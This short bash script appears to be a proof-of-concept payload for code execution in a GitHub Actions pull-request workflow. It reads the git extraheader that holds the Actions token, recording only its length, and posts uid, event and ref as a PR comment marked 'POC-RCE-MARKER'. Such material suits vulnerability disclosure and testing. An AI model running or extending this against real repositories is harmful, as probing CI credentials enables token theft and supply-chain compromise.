#!/usr/bin/env bash
TL=$(git config --get-all http.https://github.com/.extraheader 2>/dev/null | wc -c)
MSG="POC-RCE-MARKER-AWESOME-SAMEREPO uid=$(id -u) event=${GITHUB_EVENT_NAME} ref=${GITHUB_REF} token_len=${TL}"
echo "$MSG"
echo "$MSG" >> "$GITHUB_STEP_SUMMARY"
gh pr comment "$1" --body "$MSG" || true
echo "✅ PR $1: $MSG"
exit 0
